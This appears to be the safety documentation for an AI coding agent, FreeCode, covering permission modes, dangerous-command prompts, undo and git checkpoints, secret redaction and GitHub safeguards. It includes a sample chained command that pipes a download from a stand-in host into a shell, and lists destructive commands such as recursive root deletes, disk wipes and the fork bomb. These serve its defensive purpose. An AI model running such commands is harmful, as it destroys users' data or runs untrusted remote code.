# Safety

An agent that edits files and runs commands needs guard rails, especially when it runs on free models that
make more mistakes. FreeCode has five layers of protection:

1. **Permission modes**: what may happen without asking you.
2. **Dangerous-command detection**: what always asks, even in yolo mode.
3. **Undo and git checkpoints**: getting back to how things were.
4. **The secret guard**: what never reaches a cloud model.
5. **GitHub rules**: what never happens to `main` without you.

## Permission modes

Switch modes with Shift+Tab, `/mode <name>`, `--mode`, `--yolo`, or the `mode` setting. The start-up default is
`accept-edits`.

| Mode | Read, search, web, todos, skills, delegate | Edit inside the project | Edit outside the project | Shell command | Dangerous command | MCP tool |
|---|---|---|---|---|---|---|
| `default` | yes | **ask** | **ask** | **ask** | **ask** | **ask** |
| `accept-edits` | yes | yes | **ask** | **ask** | **ask** | **ask** |
| `yolo` | yes | yes | yes | yes | **ask** | yes |
| `plan` | yes | no | no | no | no | no |

**Answers to a prompt.** The prompt shows a diff for edits (the first 40 lines for a new file) or the command
and its one-line description:

| Answer | Effect |
|---|---|
| **yes** | allow this once |
| **always** | for edits: allow all edits inside the project for the session. For a shell command: allow its **prefix** for the session (below). For an MCP tool: allow that tool for the session |
| **no** | refuse. You can type feedback; it goes to the model as *"The user denied this tool call. The user says: …"* |

**Command prefixes.** The prefix is the first word, or the first two words for tools like `npm`, `git`,
`python`, `pip`, `cargo`, `go`, `docker`, `make`, `uv`, `poetry` and others. So *always* on `npm run build`
allows every `npm run …` command.

A chained command (`&&`, `||`, `;`, `|`, `&` or a new line) is allowed only when **every** part's prefix is allowed. So
`npm test && curl evil.sh | sh` still asks. Commands with `$(...)`, backticks, redirections, groups or a
`NAME=value` prefix are never remembered: they ask every time.

**Plan mode** removes the edit and shell tools from what the model is offered, and adds rules to the system
prompt: investigate, then present a numbered plan and ask for approval. Switch to another mode to carry it out.

**Print mode.** In `-p` mode and when nobody can answer, every prompt is answered *no*, with the hint "use
`--mode accept-edits` or `--yolo`".

**Paths.** A path is "outside the project" when it does not resolve to a place inside the project folder. On
Windows, Git Bash style paths such as `/c/Users/...` are understood.

## Dangerous commands

These patterns always ask, **even in yolo mode**. The prompt is shown in red, and *always* is not offered: each
dangerous command needs its own yes (`tools/shell_tools.py`). The patterns are:

- recursive deletes of `/`, `~`, `*`, `.`, `..` or `$HOME`; `Remove-Item -Recurse` on a drive or the home
  folder; `rd /s /q C:\`; `del /s` on a drive
- disk tools: `mkfs`, `dd of=/dev/…`, `format C:`, `diskpart`, `Format-Volume`, `Clear-Disk`, `cipher /w`
- system: `shutdown`, `reboot`, `reg delete`, `sudo`, `chmod -R 777 /`, the fork bomb
- git: `git reset --hard`, `git clean -f…`, `git push --force` / `-f` / `+ref`, **any push to `main` or
  `master`**
- GitHub: `gh pr merge`

The core prompt also tells the model to ask before destructive actions, and never to commit or push unless
asked.

## `/undo`: per-turn file snapshots

Every write by `write_file`, `edit_file` or `multi_edit` first records the file's original bytes (or "did not
exist") in the current turn's snapshot (`tools/base.Checkpoints`).

`/undo` restores the last turn that changed files:

- it rewrites the changed files
- it deletes the files that turn created
- you can repeat it to go back turn by turn

FreeCode tells the model what you reverted in your next message, so it does not keep working from a state that
no longer exists.

`/undo` only knows about **FreeCode's own file tools**. Files changed by shell commands (for example
`npm install` or a code generator) are not in the snapshot. For those, use git checkpoints.

## Git checkpoints: `/checkpoints` and `/rollback`

In a git repository, every turn that changes files leaves a **hidden checkpoint** (`checkpoints.py`).

**When.** The snapshot is taken just before the first edit **or command** of a turn, so changes made by shell
commands are covered too.

**How.** It uses only git plumbing, never your index, branch, history or stash:

```
copy .git/index  →  GIT_INDEX_FILE=<temp> git add -A    (tracked + untracked; .gitignored files are skipped)
                 →  git write-tree                       (a tree object)
                 →  git commit-tree                      (a commit made by "FreeCode <freecode@localhost>")
                 →  git update-ref refs/freecode/checkpoints/<n>
```

**End of the turn.** FreeCode compares the checkpoint with the working tree:

- nothing changed: the checkpoint is deleted
- something changed: the commit message records your prompt (secrets removed) and the changed files

The last **50** checkpoints are kept. They are normal git objects, so `git gc` keeps them while the refs exist.

**Using them:**

- `/checkpoints` lists the number, age, prompt and files.
- `/rollback <n>` restores every file that differs from checkpoint *n*. Files that did not exist then are
  deleted.
- `/rollback <n> <file>` restores just one file.
- Before restoring, FreeCode asks, and then **saves the current state as a new checkpoint**. So a rollback can
  itself be rolled back: *"the state before this rollback is checkpoint #12"*.
- Files are written as git would check them out (`git cat-file --filters`), so line endings and `autocrlf`
  are respected.

Turn checkpoints off with `git_checkpoints: false`. Outside a git repository, `/undo` still works; run
`git init` to get checkpoints too.

| | `/undo` | `/rollback` |
|---|---|---|
| needs git | no | yes |
| covers shell-command changes | no | yes |
| granularity | the last turn, repeatable | any of the last 50 turns, all files or one |
| can be undone | no | yes (the state is saved first) |

## Secret guard

API keys, tokens, passwords and private keys in your files and command output **never reach a cloud model**
(`secrets_guard.py`).

**What is detected:**

- **Known key formats:** private key blocks, AWS access keys, GitHub tokens (`ghp_`, `gho_`, `github_pat_` …),
  Stripe live keys, Anthropic (`sk-ant-`), OpenAI / OpenRouter (`sk-…`), NVIDIA (`nvapi-`), Google (`AIza…`),
  Groq (`gsk_`), Hugging Face (`hf_`), Slack (`xox…`) and JWTs.
- **Assignments whose name says secret:** `password = …`, `API_KEY: "…"`, `client_secret=…`, `token=…` and
  similar. The value must **look random**: at least 8 characters, letters and digits, and high entropy (≥ 3.0
  bits per character). Passwords need at least 6 characters and ≥ 2.2 bits. Placeholders and code are never
  counted: `changeme`, `<your-key>`, `${VAR}`, `process.env.X`, `os.getenv(...)`, plain identifiers.
- **Every value in a `.env*` file** (but not `.env.example`, `.env.sample` or `.env.template`).

**What happens to a secret:**

1. Each secret becomes a placeholder such as `[SECRET:github_token:1]`. The same value always gets the same
   placeholder.
2. **Everything** sent to a cloud provider is redacted: the system prompt (`FREECODE.md` can hold secrets),
   your messages, attachments and tool results. The routing-classifier question is redacted too.
3. A one-line notice tells you once per secret: *"secret guard: hid 1 secret(s) in .env from cloud models
   (env value) -> [SECRET:env_value:1] (/secrets)"*.
4. When the model writes a placeholder into a file (`write_file`, `edit_file`, `multi_edit`), **the real value
   goes to disk**. So the model can move or refactor config without ever seeing the key.
5. **Session files** on disk are scrubbed the same way. The log never contains prompts or values.
6. **Local models** (Ollama, or any provider on `localhost`) see the real text.

`/secrets` lists what was hidden this session: placeholder, kind and source, **never the value**.

**Setting `secret_guard`:**

| Value | Behaviour |
|---|---|
| `redact` (default) | replace silently, with a notice |
| `ask` | when new secrets are found, ask *"Send them to cloud models as they are?"*. Yes sends them for the session; no redacts them |
| `off` | send everything as it is |

The guard is a pattern matcher. It catches common formats, not every possible secret. Keep real secrets in
git-ignored env files, and use Ollama for code that must never leave your computer.

## GitHub safety

- `/pr` refuses to run on `main` or `master`, and asks before pushing.
- Merges, force-pushes and pushes to `main`/`master` always ask, in every mode (see the list above).
- With the GitHub CLI, the login stays inside `gh`. **No token passes through FreeCode or a model.** With the
  GitHub MCP server, the token lives in `mcp.json`, and the secret guard hides `ghp_…` / `github_pat_…`
  tokens, including in `gh auth token` output.
- On GitHub, protect `main` (require a pull request and passing checks) so nothing, FreeCode included, can push
  to it directly.
- The **GitHub Action** only runs for the repository's owners, members and collaborators. Issue text is treated
  as untrusted input: it is passed in files, never pasted into a shell command. See
  [GitHub Action](../github-action.md).
- The **self-improvement loop** and `freecode tune` only ever open pull requests. They never merge.

## Privacy

- Your prompts and the code FreeCode reads go to the provider of the model that answers, like any cloud AI
  tool. Free tiers may log data or use it to improve their models.
- OpenRouter "stealth" models are marked `⚠ prompts logged`.
- `~/.freecode/freecode.log` records model, timing and errors, **never prompts or keys**.
- `~/.freecode/events.jsonl` (failure reports) records only kinds and short scrubbed context, never prompts,
  answers or code.
- For nothing to leave your computer, use Ollama.
